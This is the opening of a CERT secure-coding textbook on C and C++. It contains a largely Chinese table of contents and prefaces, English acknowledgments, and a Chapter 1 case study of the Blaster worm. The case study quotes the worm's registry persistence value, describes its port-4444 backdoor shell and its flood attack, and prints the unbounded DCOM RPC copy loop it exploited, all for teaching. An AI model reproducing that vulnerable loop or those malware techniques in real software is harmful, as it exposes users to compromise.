# C和C++ 安全编程






![](img/306ff08bf9633cc820247ee762b7c9da_3_2.png)

献给我的妻子 Rhonda，以及我们的孩子 Chelsea 和 Jordan


## 第 1 章 手持剪刀奔跑

### 1.1 评估威胁
- 成本是多少？
- 威胁是谁？
- 软件安全

### 1.2 安全概念
- 安全策略
- 安全缺陷
- 漏洞
- 利用
- 缓解措施

### 1.3 C 和 C++
- 简史
- C 语言存在什么问题？
- 遗留代码
- 其他语言

### 1.4 开发平台
- 操作系统
- 编译器

### 1.5 总结

### 1.6 进一步阅读

## 第 2 章 字符串

### 2.1 字符串
- 字符串数据类型
- UTF-8
- 宽字符串
- 字符串字面量
- C++ 中的字符串
- 字符类型
- 字符串大小

### 2.2 常见字符串操作错误
- 字符串复制边界不当
- 离一错误
- 空终止错误
- 安全缺陷：IsPasswordOK
- 缓冲区溢出
- 进程内存组织
- 栈管理
- 栈粉碎
- 代码注入
- 弧注入
- 面向返回编程

### 2.4 字符串缓解策略
- 字符串处理
- C11 附录 K 边界检查接口
- 动态分配函数
- C++ std::basic_string
- 使字符串对象引用失效
- basic_string 使用中的其他常见错误

### 2.5 字符串处理函数
- gets()
- C99
- C11 附录 K 边界检查接口：gets_s()
- 动态分配函数
- strcpy() 和 strcat()
- C99
- strcpy() 和 strcat()
- memcpy() 和 memmove()
- strlen()

### 2.6 运行时保护策略
- 检测与恢复
- 输入验证
- 对象大小检查
- Visual Studio 编译器生成的运行时检查
- 栈金丝雀
- 栈粉碎保护器（ProPolice）
- 操作系统策略
- 检测与恢复
- 不可执行栈
- W^X
- PaX
- 未来方向

### 2.7 著名漏洞
- 远程登录
- Kerberos

### 2.8 总结

### 2.9 进一步阅读

## 第 3 章 指针诡计

### 3.1 数据位置

### 3.2 函数指针

### 3.3 对象指针

### 3.4 修改指令指针

### 3.5 全局偏移表

### 3.6 .dtors 节

### 3.7 虚指针

### 3.8 atexit() 和 on_exit() 函数

### 3.9 longjmp() 函数

### 3.10 异常处理
- 结构化异常处理
- 系统默认异常处理

### 3.11 缓解策略
- 栈金丝雀
- W^X
- 函数指针编码和解码

### 3.12 总结

### 3.13 进一步阅读

## 第 4 章 动态内存管理

### 4.1 C 内存管理
- C 标准内存管理函数
- 对齐
- alloca() 和变长数组

### 4.2 常见 C 内存管理错误
- 初始化错误
- 未检查返回值
- 解引用空指针或无效指针
- 引用已释放内存
- 多次释放内存
- 内存泄漏
- 零长度分配
- DR #400

### 4.3 C++ 动态内存管理
- 分配函数
- 释放函数
- 垃圾回收

### 4.4 常见 C++ 内存管理错误
- 未正确检查分配失败
- 内存管理函数配对不当
- 多次释放内存
- 释放函数抛出异常

### 4.5 内存管理器

### 4.6 Doug Lea 的内存分配器
- 堆上的缓冲区溢出

### 4.7 双重释放漏洞
- 写入已释放内存
- RtlHeap





### 缓冲区溢出（续）

### 4.8 缓解策略
- 空指针
- 一致的内存管理约定
- phkmalloc
- 随机化
- OpenBSD
- jemalloc 内存管理器
- 静态分析
- 运行时分析工具

### 4.9 著名漏洞
- CVS 缓冲区溢出漏洞
- Microsoft 数据访问组件 (MDAC)
- CVS 服务器双重释放
- MIT Kerberos 5 中的漏洞

### 4.10 总结

## 第 5 章 整数安全

### 5.1 整数安全简介

### 5.2 整数数据类型
- 无符号整数类型
- 绕回
- 有符号整数类型
- 有符号整数范围
- 整数溢出
- 字符类型
- 数据模型
- 其他整数类型

### 5.3 整数转换
- 整数转换
- 整数转换等级
- 整数提升
- 通常算术转换
- 从无符号整数类型转换
- 从有符号整数类型转换
- 转换影响

### 5.4 整数运算
- 赋值
- 加法
- 减法
- 乘法
- 除法和余数
- 移位

### 5.5 整数漏洞
- 漏洞
- 绕回
- 转换和截断错误
- 无异常整数逻辑错误

### 5.6 缓解策略
- 整数类型选择
- 抽象数据类型
- 任意精度算术
- 范围检查
- 前置条件和后置条件测试
- 安全整数库
- 溢出检测
- 编译器生成的运行时检查
- 可验证的范围内操作
- 仿佛无限范围整数模型
- 测试和分析

### 5.7 总结

## 第 6 章 格式化输出

### 6.1 可变参数函数

### 6.2 格式化输出函数
- 格式字符串
- GCC
- Visual C++

### 6.3 利用格式化输出函数
- 缓冲区溢出
- 输出流
- 崩溃程序
- 查看栈内容
- 查看内存内容
- 覆盖内存
- 国际化
- 宽字符格式字符串漏洞

### 6.4 栈随机化
- 击败栈随机化
- 用两个字写入地址
- 直接参数访问

### 6.5 缓解策略
- 将用户输入排除在格式字符串之外
- 静态内容的动态使用
- 限制写入的字节
- C11 附录 K 边界检查接口
- iostream 与 stdio
- 测试
- 编译器检查
- 静态污点分析
- 修改可变参数函数实现
- Exec Shield
- FormatGuard
- 静态二进制分析

### 6.6 著名漏洞
- 华盛顿大学 FTP 守护进程
- CDE ToolTalk
- Etercap 版本 NG-0.7.2

### 6.7 总结

### 6.8 进一步阅读

## 第 7 章 并发

### 7.1 多线程

### 7.2 并行性
- 数据并行性
- 任务并行性

### 7.3 性能目标
- Amdahl 定律

### 7.4 常见错误
- 竞争条件
- 值损坏
- 易变对象

### 7.5 缓解策略
- 内存模型
- 同步原语
- 线程角色分析（研究）
- 不可变数据结构
- 并发代码属性

### 7.6 缓解陷阱
- 死锁
- 过早释放锁
- 竞争
- ABA 问题

### 7.7 著名漏洞
- 多核动态随机存取存储器 (DRAM) 系统中的 DoS 攻击
- 系统调用包装器中的并发漏洞

### 7.8 总结

## 第 8 章 文件 I/O

### 8.1 文件 I/O 基础
- 文件系统
- 特殊文件

### 8.2 文件 I/O 接口
- 数据流
- 打开和关闭文件
- POSIX
- C++ 中的文件 I/O

### 8.3 访问控制
- UNIX 文件权限
- 进程特权
- 更改特权
- 管理特权
- 管理权限

### 8.4 文件标识
- 目录遍历
- 等效错误
- 符号链接
- 规范化
- 硬链接
- 设备文件
- 文件属性

### 8.5 竞争条件
- 检查时间，使用时间 (TOCTOU)
- 创建而不替换
- 独占访问
- 共享目录

### 8.6 缓解策略
- 关闭竞争窗口
- 消除竞争对象
- 控制对竞争对象的访问
- 竞争检测工具

### 8.7 总结

## 第 9 章 推荐实践

### 9.1 安全开发生命周期
- TSP-Secure
- 规划与跟踪
- 质量管理

### 9.2 安全培训

### 9.3 需求
- 安全编码标准
- 安全质量需求工程
- 使用/误用用例

### 9.4 设计
- 安全软件开发原则
- 威胁建模
- 分析攻击面
- 现有代码中的漏洞
- 安全包装器
- 输入验证
- 信任边界
- 黑名单
- 白名单
- 测试

### 9.5 实现
- 编译器安全功能
- 仿佛无限范围 (AIR) 整数模型
- Safe-Secure C/C++
- 静态分析
- 源代码分析实验室 (SCALe)
- 防御纵深

### 9.6 验证
- 静态分析
- 渗透测试
- 模糊测试
- 代码审计
- 开发者指南和检查表
- 独立安全审查
- 攻击面审查

### 9.7 总结

### 9.8 进一步阅读
- 参考文献
- 缩略语
- 索引

## 前言

社会对网络化软件系统的依赖度日益增加，针对这些系统的攻击数量也随之增加。这些攻击——针对政府、企业、教育机构和个人——已导致敏感数据丢失和泄露、系统损坏、生产力损失和财务损失。

虽然当今互联网上的许多攻击仅仅是一种骚扰，但越来越多的证据表明，犯罪分子、恐怖分子和其他恶意行为者将软件系统中的漏洞视为实现其目标的工具。今天，软件漏洞的发现速度每年超过 4,000 个。这些漏洞是由未能充分保护系统的软件设计和实现，以及未能充分关注消除导致安全缺陷的实现缺陷的开发实践造成的。

随着漏洞的增加，攻击的复杂性和有效性也在稳步提升。入侵者会迅速为产品中发现的漏洞开发利用脚本。然后他们使用这些脚本来攻破计算机，并共享这些脚本，以便其他攻击者可以使用它们。这些脚本与自动扫描网络中易受攻击系统、攻击它们、攻破它们并利用它们进一步传播攻击的程序相结合。

随着每年发现的大量漏洞，管理员越来越不堪重负，难以修补现有系统。补丁可能难以应用，并且可能会产生意外的副作用。在供应商发布安全补丁后，可能需要数月甚至数年，才能修复 90% 到 95% 的易受攻击计算机。

互联网用户高度依赖互联网社区整体快速响应安全攻击的能力，以确保损失最小化并迅速击败攻击。然而，今天很明显，我们正在达到被动解决方案的有效性极限。虽然各个响应组织都在努力简化和自动化其流程，但商业软件产品中的漏洞数量已达到一个水平，除了资源最充足的组织外，几乎不可能跟上漏洞修复的步伐。

大多数产品的安全性几乎没有改善的迹象；许多软件开发人员不了解关于漏洞原因的经验教训，或未能应用充分的缓解策略。这一点从 CERT/CC 继续在较新版本的产品中看到与较早版本相同类型的漏洞中得到证明。

这些因素综合起来表明，即使在我们可以合理期望实现的最佳响应时间内，我们也可以预期许多攻击会造成重大经济损失和服务中断。

积极、协调的响应仍然是必要的，但我们还必须构建更安全的系统，使其不那么容易被攻破。

## 关于《C 和 C++ 安全编码》

《C 和 C++ 安全编码》探讨了 C 和 C++ 中导致自 1988 年 CERT 成立以来记录的最常见、最危险、最具破坏性的软件漏洞的根本编程错误。本书出色地提供了对导致这些漏洞的编程错误的深入工程分析，以及可以有效且务实地应用以减少或消除利用风险的缓解策略。

自 1987 年 4 月 Robert 首次加入 SEI 以来，我一直与他合作。Robert 是一位技术娴熟、知识丰富的软件工程师，他证明自己擅长详细的软件漏洞分析以及传达他的观察和发现。因此，本书对软件开发人员面临的最常见问题进行了细致的处理，并提供了实用的解决方案。Robert 在软件开发方面的丰富背景也使他对在开发安全代码时必须平衡的性能、可用性和其他质量属性之间的权衡有所了解。除了 Robert 的能力之外，本书还代表了 CERT 运营收集和提炼的知识，以及 CERT/CC 漏洞分析团队、CERT 运营人员和软件工程研究所编辑及支持人员的出色工作。

—理查德·D·佩蒂亚
CERT 主任




## 前言

CERT 由国防高级研究计划署（DARPA）于 1988 年 11 月成立，以应对莫里斯蠕虫事件，该事件导致 1988 年 11 月 10% 的互联网系统停止运行。CERT 位于宾夕法尼亚州匹兹堡的软件工程研究所（SEI），这是一个由美国国防部赞助的联邦资助研究与开发中心。

CERT 最初的重点是事件响应和分析。事件包括成功的攻击，例如入侵和拒绝服务攻击，以及攻击尝试、探测和扫描。自 1988 年以来，CERT 已接到超过 22,665 个热线电话，报告计算机安全事件或请求信息，并处理了超过 319,992 起计算机安全事件。每年报告的事件数量持续增长。

响应事件虽然必要，但不足以保障互联网和互联信息系统的安全。分析表明，大多数事件是由木马、社会工程和利用软件漏洞引起的，包括软件缺陷、设计决策、配置决策以及系统之间的意外交互。CERT 监控公开的漏洞信息来源，并定期接收漏洞报告。自 1995 年以来，已报告超过 16,726 个漏洞。收到报告后，CERT 分析潜在漏洞，并与技术生产商合作，告知其产品中的安全缺陷，并促进和跟踪他们对这些问题的响应。1

1. CERT 与超过 1,900 名硬件和软件开发人员交互。

2. 有关当前统计信息，请参见 www.cert.org/stats/cert_stats.html。

与事件报告类似，漏洞报告的数量也在以惊人的速度增长。2 尽管管理漏洞将流程前移，但这仍不足以解决互联网和信息系统安全问题。为了应对日益增长的漏洞和事件数量，越来越明显的是，必须从源头着手解决问题，即在软件开发和持续维护过程中努力防止软件漏洞的引入。对现有漏洞的分析表明，相对较少的根本原因导致了大多数漏洞。本书的目标是教育开发人员了解这些根本原因以及可以采取的措施，以防止引入漏洞。

## 受众

《C 和 C++ 安全编码》应对任何参与 C 和 C++ 软件开发或维护的人都有用。

- 如果你是 C/C++ 程序员，本书将教你如何识别导致软件漏洞的常见编程错误，了解这些错误如何被利用，并以安全的方式实现解决方案。
- 如果你是软件项目经理，本书将识别软件漏洞的风险和后果，以指导安全软件开发的投资。
- 如果你是计算机科学专业的学生，本书将教你有助于避免养成不良编程习惯的编程实践，并使你能够在职业生涯中开发安全程序。
- 如果你是安全分析师，本书将详细描述常见漏洞，识别检测这些漏洞的方法，并提供实用的避免策略。

## 组织与内容

《C 和 C++ 安全编码》为 C 和 C++ 编程中的安全实践提供了实用指导。编写安全程序需要安全的设计。但是，即使是最好的设计，如果开发人员不了解 C 和 C++ 编程中固有的众多安全陷阱，也可能导致不安全的程序。本书详细解释了 C 和 C++ 中的常见编程错误，并描述了这些错误如何导致易受利用的代码。本书专注于 C 和 C++ 编程语言及其相关库中固有的安全问题。它不强调涉及与数据库和 Web 服务器等外部系统交互的安全问题，因为这些本身就是丰富的主题。本书的意图是，无论具体应用如何，任何参与开发安全 C 和 C++ 程序的人都能从中受益。

《C 和 C++ 安全编码》围绕软件工程师通常实现的具有潜在安全后果的功能能力进行组织，例如格式化输出和算术运算。每一章都描述了可能导致漏洞的不安全编程实践和常见错误、这些编程缺陷如何被利用、利用的潜在后果以及安全替代方案。软件漏洞的根本原因，例如缓冲区溢出、整数类型范围错误和无效格式字符串，在适用的地方被识别和解释。每一章都描述了安全实现功能能力的策略，以及在现有代码中发现漏洞的技术。

本书包含以下章节：

- **第 1 章** 对问题进行了概述，介绍了安全术语和概念，并深入解释了为什么 C 和 C++ 程序中存在如此多的漏洞。
- **第 2 章** 描述了 C 和 C++ 中的字符串操作、常见安全缺陷及其导致的漏洞，包括缓冲区溢出和栈破坏。本章考察了代码注入和弧注入漏洞利用。
- **第 3 章** 介绍了 _任意内存写入_ 漏洞利用，允许攻击者将单个地址写入内存中的任何位置。本章描述了如何利用这些漏洞在受攻击的机器上执行任意代码。由任意内存写入导致的漏洞将在后续章节中讨论。
- **第 4 章** 描述了动态内存管理。本章介绍了动态分配的缓冲区溢出、向已释放内存写入以及双重释放漏洞。
- **第 5 章** 涵盖了整数安全问题（涉及整数的安全问题），包括整数溢出、符号错误和截断错误。
- **第 6 章** 描述了格式化输出函数的正确和错误用法。本章描述了因错误使用这些函数而导致的格式字符串和缓冲区溢出漏洞。
- **第 7 章** 专注于并发以及可能由死锁、竞争条件和无效内存访问序列导致的漏洞。
- **第 8 章** 描述了与文件 I/O 相关的常见漏洞，包括竞争条件和检查时间，使用时间（TOCTOU）漏洞。
- **第 9 章** 推荐了特定的开发实践，以提高 C / C++ 应用程序的整体安全性。这些建议是除每章中针对特定漏洞类别的建议之外的补充建议。

_C 和 C++ 安全编码_ 包含数百个安全和不安全代码示例以及示例漏洞利用。几乎所有这些示例都使用 C 和 C++，尽管会与其他语言进行比较。这些示例针对 Windows 和 Linux 操作系统实现。虽然特定示例通常在一个或多个特定环境中编译和测试，但会对漏洞进行评估，以确定它们是特定于编译器版本、操作系统、微处理器、适用的 C 或 C++ 标准、小端或大端架构以及执行堆栈架构，还是可以推广到这些方面的。

本书以及基于本书的在线课程，重点介绍了经常导致软件漏洞的常见 C 和 C++ 编程错误。但是，由于大小和空间限制，并未涵盖每个潜在的漏洞来源。有关 _C 和 C++ 安全编码_ 的其他和更新的信息、活动日程和新闻可在 www.cert.org/books/secure-coding/ 上查阅。书中讨论的漏洞还与 US-CERT 漏洞注释数据库中的现实世界示例相互引用，网址为 www.kb.cert.org/vuls/。

可通过卡内基梅隆大学的开放学习计划（OLI）访问随附本书的在线安全编码课程，网址为 https://oli.cmu.edu/。输入课程密钥：0321822137。




## Acknowledgments

I would like to acknowledge the contributions of all those who made this book possible. First, I would like to thank Noopur Davis, Chad Dougherty, Doug Gwyn, David Keaton, Fred Long, Nancy Mead, Robert Mead, Gerhard Muenz, Rob Murawski, Daniel Plakosh, Jason Rafail, David Riley, Martin Sebor, and David Svoboda for contributing chapters to this book. I would also like to thank the following researchers for their contributions: Omar Alhazmi, Archie Andrews, Matthew Conover, Jeffrey S. Gennari, Oded Horovitz, Poul-Henning Kamp, Doug Lea, Yashwant Malaiya, John Robert, and Tim Wilson.

I would also like to thank SEI and CERT managers who encouraged and supported my efforts: Jeffrey Carpenter, Jeffrey Havrilla, Shawn Hernan, Rich Pethia, and Bill Wilson.

Thanks also to my editor, Peter Gordon, and to the folks at Addison-Wesley. Jennifer Andrews, Kim Boedigheimer, John Fuller, Eric Garulay, Stephane Nakib, Elizabeth Ryan, and Barbara Wood.

I would also like to thank everyone who helped develop the Open Learning Initiative course, including the learning scientist who helped design the course, Marsha Lovett, and everyone who helped implement the course, including Norman Bier and Alexandra Drozd.

I would also like to thank the following reviewers for their thoughtful comments and insights: Tad Anderson, John Benito, William Bulley, Corey Cohen, Will Dormann, William Fithen, Robin Eric Fredericksen, Michael Howard, Michael Kaelbling, Amit Kalani, John Lambert, Jeffrey Lanza, David LeBlanc, Ken MacInnis, Gary McGraw, Randy Meyers, Philip Miller, Patrick Mueller, Dave Mundie, Craig Partridge, Brad Rubbo, Tim Shimeall, Michael Wang, and Katie Wasko.

I would like to thank the remainder of the CERT team for their support and assistance, without which I would never have been able to complete this book. And last but not least, I would like to thank our in-house editors and librarians who helped make this work possible: Rachel Callison, Pamela Curtis, Len Estrin, Eric Hayes, Carol J. Lallier, Karen Riley, Sheila Rosenthal, Pennie Walters, and Barbara White.

## About the Author

![](img/306ff08bf9633cc820247ee762b7c9da_17_0.png)

Robert C. Seacord is the Secure Coding Technical Manager in the CERT Program of Carnegie Mellon's Software Engineering Institute (SEI) in Pittsburgh, Pennsylvania. The CERT Program is a trusted provider of operationally relevant cybersecurity research and innovative and timely responses to our nation's cybersecurity challenges. The Secure Coding Initiative works with software developers and software development organizations to eliminate vulnerabilities resulting from coding errors before they are deployed. Robert is also an adjunct professor in the School of Computer Science and the Information Networking Institute at Carnegie Mellon University. He is the author of _The CERT C Secure Coding Standard_ (Addison-Wesley, 2008) and coauthor of _Building Systems from Commercial Components_ (Addison-Wesley, 2002), _Modernizing Legacy Systems_ (Addison-Wesley, 2003), and _The CERT Oracle Secure Coding Standard for Java_ (Addison-Wesley, 2011). He has also published more than forty papers on software security, component-based software engineering, Web-based system design, legacy-system modernization, component repositories and search engines, and user interface design and development. Robert has been teaching Secure Coding in C and C++ to private industry, academia, and government since 2005. He started programming professionally for IBM in 1982, working in communications and operating system software, processor development, and software engineering. Robert has also worked at the X Consortium, where he developed and maintained code for the Common Desktop Environment and the X Window System. He represents Carnegie Mellon University (CMU) at the ISO/IEC JTC1/SC22/WG14 international standardization working group for the C programming language.

![](img/306ff08bf9633cc820247ee762b7c9da_17_1.png)

Current and former members of the CERT staff who contributed to the development of this book. From left to right: Daniel Plakosh, Archie Andrews, David Svoboda, Dean Sutherland, Brad Rubbo, Jason Rafail, Robert Seacord, Chad Dougherty.

> To live without evil belongs only to the gods.
> —Sophocles, Fragments, 1. 683

Computer systems are not vulnerable to attack. *We are vulnerable to attack through our computer systems.*

The W32.Blaster.Worm, discovered “in the wild” on August 11, 2003, is a good example of how security flaws in software make us vulnerable. Blaster can infect any unpatched system connected to the Internet without user involvement. Data from Microsoft suggests that at least 8 million Windows systems have been infected by this worm [Lemos 2004]. Blaster caused a major disruption as some users were unable to use their machines, local networks were saturated, and infected users had to remove the worm and update their machines.

The chronology, shown in Figure 1.1, leading up to and following the criminal launch of the Blaster worm shows the complex interplay among software companies, security researchers, persons who publish exploit code, and malicious attackers.

![](img/306ff08bf9633cc820247ee762b7c9da_18_0.png)

### Figure 1.1. Blaster timeline

The Last Stage of Delirium (LSD) Research Group discovered a buffer overflow vulnerability in RPC¹ that deals with message exchange over TCP/IP. The failure is caused by incorrect handling of malformed messages. The vulnerability affects a distributed component object model (DCOM) interface with RPC that listens on RPC-enabled ports. This interface handles activation requests sent by client machines to the server. Successful exploitation of this vulnerability allows an attacker to run arbitrary code with local system privileges on an affected system.

- 1. Remote procedure call (RPC) is an interprocess communication mechanism that allows a program running on one computer to execute code on a remote system. The Microsoft implementation is based on the Open Software Foundation (OSF) RPC protocol but adds Microsoft-specific extensions.

In this case, the LSD group followed a policy of responsible disclosure by working with the vendor to resolve the issue before going public. On July 16, 2003, Microsoft released Microsoft Security Bulletin MS03-026,² LSD released a special report, and the coordination center at CERT (CERT/CC) released vulnerability note VU#568148³ detailing this vulnerability and providing patch and workaround information. On the following day, the CERT/CC also issued CERT Advisory CA-2003-16, “Buffer Overflow in Microsoft RPC.”⁴

- 2. See www.microsoft.com/technet/security/bulletin/MS03-026.mspx.
- 3. See www.kb.cert.org/vuls/id/568148.
- 4. See www.cert.org/advisories/CA-2003-16.html.

Nine days later, on July 25, a security research group called Xfocus published an exploit for the vulnerability identified by the security bulletin and patch. Xfocus describes itself as “a non-profit and free technology organization” that was founded in 1999 in China and is devoted to “research and demonstration of weaknesses related to network services and communication security.” In essence, Xfocus analyzed the Microsoft patch by reverse engineering it to identify the vulnerability, developed a means to attack the vulnerability, and made the exploit publicly available [Charney 2003].

H. D. Moore (founder of the Metasploit Project) improved the Xfocus code to exploit additional operating systems. Soon exploit tools were released that enabled hackers to send commands through IRC networks. Indications of these attacks were discovered on August 2 [de Kere 2003].

With the DEF CON hacker convention scheduled for August 2–3, it was widely expected that a worm would be released that used this exploit (not necessarily by people attending DEF CON but simply because of the attention to hacking that the conference brings). The Department of Homeland Security issued an alert on August 1, and the Federal Computer Incident Response Center (FedCIRC), the National Communications System (NCS), and the National Infrastructure Protection Center (NIPC) were actively monitoring for exploits. On August 11, only 26 days after release of the patch, the Blaster worm was discovered as it spread through the Internet. Within 24 hours, Blaster had infected 336,000 computers [Pethia 2003a]. By August 14, Blaster had infected more than 1 million computers; at its peak, it was infecting 100,000 systems per hour [de Kere 2003].

Blaster is an aggressive worm that propagates via TCP/IP, exploiting a vulnerability in the DCOM RPC interface of Windows. When Blaster executes, it checks to see if the computer is already infected and if the worm is running. If so, the worm does not infect the computer a second time. Otherwise, Blaster adds the value

```
"windows_auto_update"="msblast.exe"
```

to the registry key

```
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
```

so that the worm runs when Windows is started. Next, Blaster generates a random IP address and attempts to infect the computer with that address. The worm sends data on TCP port 135 to exploit the DCOM RPC vulnerability on either Windows XP or Windows 2000. Blaster listens on UDP port 69 for a request from a computer to which it was able to connect using the DCOM RPC exploit. When it receives a request, it sends the msblast.exe file to that computer and executes the worm [Hoogstraten 2003].

The worm uses cmd.exe to create a back-door remote shell process that listens on TCP port 4444, allowing an attacker to issue remote commands on the compromised system. Blaster also attempts to launch a denial-of-service (DoS) attack on Windows Update to prevent users from downloading the patch. The DoS attack is launched on a particular date in the form of a SYN flood⁵ on port 80 of windowsupdate.com.

- 5. SYN flooding is a method that the user of a hostile client program can use to conduct a DoS attack on a computer server. The hostile client repeatedly sends SYN (synchronization) packets to every port on the server, using fake IP addresses.

Even when Blaster does not successfully infect a target system, the DCOM RPC buffer overflow exploit kills the svchost.exe process on Windows NT, Windows 2000, Windows XP, and Windows 2003 systems scanned by the worm. On Windows NT and Windows 2000, the system becomes unstable and hangs. Windows XP and Windows 2003 initiate a reboot by default.

The launch of Blaster was not a surprise. On June 25, 2003, a month before the initial vulnerability disclosure that led to Blaster, Richard Pethia, director of the CERT/CC, testified before the House Select Committee on Homeland Security Subcommittee on Cybersecurity, Science, and Research and Development [Pethia 2003a] that

> the current state of Internet security is cause for concern. Vulnerabilities associated with the Internet put users at risk. Security measures that were appropriate for mainframe computers and small, well-defined networks inside an organization are not effective for the Internet, a complex, dynamic world of interconnected networks with no clear boundaries and no central control. Security issues are often not well understood and are rarely given high priority by many software developers, vendors, network managers, or consumers.

Economic damage from the Blaster worm has been estimated to be at least $525 million. The cost estimates include lost productivity, wasted hours, lost sales, and extra bandwidth costs [Pethia 2003b]. Although the impact of Blaster was impressive, the worm could easily have been more damaging if, for example, it erased files on infected systems. Based on a parameterized worst-case analysis using a simple damage model, Nicholas Weaver and Vern Paxson [Weaver 2004] estimate that a plausible worst-case worm could cause $50 billion or more in direct economic damage by attacking widely used services in Microsoft Windows and carrying a highly destructive payload (for example, destroying the primary hard drive controller, overwriting CMOS RAM, or erasing flash memory).

The flawed logic exploited by the W32.Blaster.Worm is shown in Figure 1.2⁶. The error is that the while loop on lines 21 and 22 (used to extract the host name from a longer string) is not sufficiently bounded. Once identified, this problem can be trivially repaired, for example, by adding a second condition to the controlling expression of the while loop, which terminates the search before the bounds of the wide string referenced by pwszTemp or by pwszServerName is exceeded.

- 6. Special thanks to Microsoft for supplying this code fragment.





```c
01 error_status_t_RemoteActivation(
02 ..., WCHAR *pwszObjectName, ... ) {
03 *phr = GetServerPath(pwszObjectName, &pwszObjectName);
04 ...
05 }
06
07 HRESULT GetServerPath(
08 WCHAR *pwszPath, WCHAR **pwszServerPath ) {
09 WCHAR *pwszFinalPath = pwszPath;
10 WCHAR wszMachineName[MAX_COMPUTERNAME_LENGTH_FQDN+1];
11 hr = GetMachineName(pwszPath, wszMachineName);
12 *pwszServerPath = pwszFinalPath;
13 }
14
15 HRESULT GetMachineName(
16 WCHAR *pwszPath,
17 WCHAR wszMachineName[MAX_COMPUTERNAME_LENGTH_FQDN+1])
18 {
19 pwszServerName = wszMachineName;
20 LPWSTR pwszTemp = pwszPath + 2;
21 while ( *pwszTemp != L'\\' )
22 *pwszServerName++ = *pwszTemp++;
23 ...
24 }
```

图 1.2. W32.Blaster.Worm 利用的有缺陷的逻辑

### 1.1. 评估威胁

生产不安全软件系统的风险可以通过查看历史风险和未来攻击的潜力来评估。历史风险可以通过查看已实施犯罪的类型和成本来衡量，尽管普遍认为这些犯罪报告不足。未来攻击的潜力至少可以部分通过评估新兴威胁和现有软件系统的安全性来衡量。

### 成本是多少？

2010 年网络安全观察调查（2010 CyberSecurity Watch Survey）由 CSO 杂志与美国特勤局、卡内基梅隆大学软件工程研究所 CERT 计划以及德勤安全与隐私服务中心合作开展 [CSO 2010]，调查显示，2007 年至 2009 年间网络犯罪受害者人数有所下降（60% 对比 66%），但受影响组织中的网络犯罪事件数量显著增加。在 2008 年 8 月至 2009 年 7 月期间，调查的 523 名受访者中有三分之一以上（37%）相比前一年经历了网络犯罪增加，16% 报告货币损失增加。在经历电子犯罪的人中，25% 报告运营损失，13% 表示财务损失，15% 声称因此受到声誉损害。受访者报告称，因电子犯罪每个组织平均损失 394,700 美元。

仅美国的网络犯罪成本估计每年从数百万美元到高达一万亿美元不等。然而，真实成本由于多种原因难以量化，包括以下几点：

- 大量网络犯罪（72%，根据 2010 年网络安全观察调查 [CSO 2010]）未被报告，甚至未被察觉。
- 统计数据有时不可靠——根据来源不同，可能被高报或低报（例如，银行可能出于避免消费者对网上银行信任流失的动机而低报成本）。根据计算机安全研究所（CSI）开展的 2010/2011 年计算机犯罪与安全调查，“前所未有的少数受访者愿意分享其遭受的美元损失的具体信息” [CSI 2011]。
- 间接成本（例如，消费者对在线服务信任的丧失——这对于银行来说，会导致电子交易手续费收入减少和维持员工的成本增加 [Anderson 2012]）也常被高报或低报，或未被所有报告机构计入。
- 传统犯罪（例如，今天仅因为大部分互动现在在线上进行而被视为网络犯罪的税务和福利欺诈）与“因互联网而存在”的新犯罪之间的界限往往模糊不清 [Anderson 2012]。罗斯·安德森（Ross Anderson）及其同事应英国国防部的请求，对网络犯罪成本进行了系统研究 [Anderson 2012]。表 1.1 突出了他们关于网络犯罪估计全球成本的一些发现。

表 1.1. 已知估计对成本类别覆盖情况的判断*

| 网络犯罪类型 | 全球估计（百万美元） | 参考期间 |
| :--- | :--- | :--- |
| **真正网络犯罪的成本** | | |
| 网上银行欺诈 | 320 | 2007 |
| 钓鱼 | 70 | 2010 |
| 恶意软件（消费者） | 300 | 2010 |
| 恶意软件（企业） | 1,000 | 2010 |
| 银行技术对策 | 97 | 2008–10 |
| 假杀毒软件 | 22 | 2010 |
| 侵犯版权的软件 | 150 | 2011 |
| 侵犯版权的音乐等 | 288 | 2010 |
| 侵犯专利的药品 | 10 | 2011 |
| 困境旅行者诈骗 | 200 | 2011 |
| 假托管诈骗 | 1,000* | 2011 |
| 预付费诈骗 | | 2011 |
| **过渡性网络犯罪的成本** | | |
| 在线支付卡欺诈 | 4,200* | 2010 |
| 离线支付卡欺诈 | | |
| 国内 | 2,100* | 2010 |
| 国际 | 2,940* | 2010 |
| 银行/商家防御成本 | 2,400 | 2010 |
| 支付欺诈的间接成本 | | |
| 信心丧失（消费者） | 10,000* | 2010 |
| 信心丧失（商家） | 20,000* | 2009 |
| PABX 欺诈 | 4,960 | 2011 |
| 网络犯罪基础设施成本 | | |
| 杀毒软件支出 | 3,400* | 2012 |
| 行业补丁成本 | 1,000 | 2010 |
| ISP 清理支出 | 40* | 2010 |
| 用户清理成本 | 10,000* | 2012 |
| 企业普遍防御成本 | 10,000 | 2010 |
| 执法支出 | 400* | 2010 |
| 传统犯罪“网络化”的成本 | | |
| 福利欺诈 | 20,000* | 2011 |
| 税务欺诈 | 125,000* | 2011 |
| 纳税申报欺诈 | 5,200 | 2011 |

*来源：改编自 R. Anderson 等人，“衡量网络犯罪成本”，在第 11 届信息安全经济学年度研讨会上发表的论文，2012 年。http://weis2012.econinfosec.org/papers/Anderson_WEIS2012.pdf。
* 估计值使用英国数据进行调整，并基于英国占世界 GDP 的份额（5%）；从英国数据推算到全球规模时应极其谨慎。

## 谁是威胁？

术语 *威胁* 在计算机安全中有多种含义。一种定义（常被军队使用）是指过去攻击的来源或可能成为未来攻击来源的个人、群体、组织或外国势力。可能的威胁示例包括黑客、内部人员、罪犯、竞争情报专业人员、恐怖分子和信息战人员。

### 黑客

黑客包括技术能力和态度各异的广泛人群。黑客通常对权威持对抗态度，并常表现出看似具有威胁的行为 [Thomas 2002]。黑客的动机来自好奇心和其他黑客的同行认可。许多黑客编写程序来*暴露计算机软件中的漏洞*。这些黑客披露漏洞的方法从负责任披露政策²到全面披露政策（尽快告诉每个人）不等。因此，黑客对安全性既可能是益处也可能是祸害。那些主要意图是未经授权访问计算机系统以窃取或破坏数据的黑客，通常被称为*破解者*。

CERT/CC 漏洞披露政策可于 www.cert.org/kb/vuln_disclosure.html 查阅。

### 内部人员

